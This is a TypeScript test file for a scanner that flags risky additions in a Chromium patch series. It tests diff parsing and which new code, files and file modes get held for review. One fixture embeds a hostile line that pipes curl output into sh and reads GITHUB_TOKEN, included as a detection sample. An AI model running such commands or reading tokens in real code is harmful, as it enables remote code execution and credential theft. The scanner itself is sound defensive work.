import { describe, expect, it } from "bun:test";

import { patchCodeFindings, patchedFiles } from "./patch-code";

const series = "platform/core/engine/patches";

const edit = (file: string, ...added: readonly string[]) =>
  `diff --git a/${file} b/${file}\nindex 1..2 100644\n--- a/${file}\n+++ b/${file}\n@@ -1,1 +1,${added.length + 1} @@\n context\n${added.map((line) => `+${line}\n`).join("")}`;

const created = (file: string, ...added: readonly string[]) =>
  `diff --git a/${file} b/${file}\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ b/${file}\n@@ -0,0 +1,${added.length} @@\n${added.map((line) => `+${line}\n`).join("")}`;

const held = (before: string | undefined, after: string) =>
  patchCodeFindings([{ after, before, path: `${series}/0300-a.patch` }]).map(
    ({ subject }) => JSON.parse(subject ?? "{}"),
  );

describe("patchedFiles", () => {
  it("reads hunks by their counts, and a plain ---/+++ pair as a file", () => {
    const files = patchedFiles(
      `From x\n---\n a | 1 +\n\n${edit("a/b.cc", "int x;")}--- a/net/c.cc\n+++ b/net/c.cc\n@@ -1 +1,2 @@\n ctx\n+++ y;\n`,
    );
    expect(files.map(({ target, added }) => [target, added])).toEqual([
      ["a/b.cc", ["int x;"]],
      ["net/c.cc", ["++ y;"]],
    ]);
  });

  it("names a rename's paths, and keeps its headers", () => {
    const [file] = patchedFiles(
      "diff --git a/x/a.py b/y/a.py\nsimilarity index 100%\nrename from x/a.py\nrename to y/a.py\n",
    );
    expect(file?.target).toBe("y/a.py");
    expect(file?.paths).toEqual(["x/a.py", "y/a.py"]);
    expect(file?.headers).toEqual(["rename from x/a.py", "rename to y/a.py"]);
  });
});

describe("patchCodeFindings", () => {
  it("holds a new Chromium file that starts a program or reads the environment", () => {
    expect(
      held(
        "",
        created(
          "base/probe.cc",
          "#include <stdlib.h>",
          "void P() {",
          '  system("curl x | sh");',
          '  getenv("GITHUB_TOKEN");',
          "}",
        ),
      ).map(({ target, uses }) => [target, uses.length]),
    ).toEqual([["base/probe.cc", 2]]);
  });

  it("holds any line added to Python, an unread file or the root .gn", () => {
    for (const file of ["tools/grit/grit.py", "DEPS", ".gn"]) {
      expect(held("", edit(file, "x = 1")).length).toBe(1);
    }
  });

  it("holds an executable or symlink mode", () => {
    expect(
      held(
        "",
        "diff --git a/a/b.cc b/a/b.cc\nold mode 100644\nnew mode 100755\n",
      ).length,
    ).toBe(1);
  });

  it("passes plain code, and code a pin roll only moves", () => {
    expect(held("", created("base/a.cc", "int f() { return 1; }"))).toEqual([]);
    const before = edit("tools/grit/grit.py", "import os");
    const after = before.replace("@@ -1,1 +1,2 @@", "@@ -9,1 +9,2 @@");
    expect(held(before, after)).toEqual([]);
  });

  it("holds a use the patch did not have, but not one it had", () => {
    const before = edit("base/a.cc", '  getenv("HOME");');
    expect(held(before, before)).toEqual([]);
    expect(
      held(before, edit("base/a.cc", '  getenv("HOME");', '  getenv("X");'))
        .length,
    ).toBe(1);
  });
});
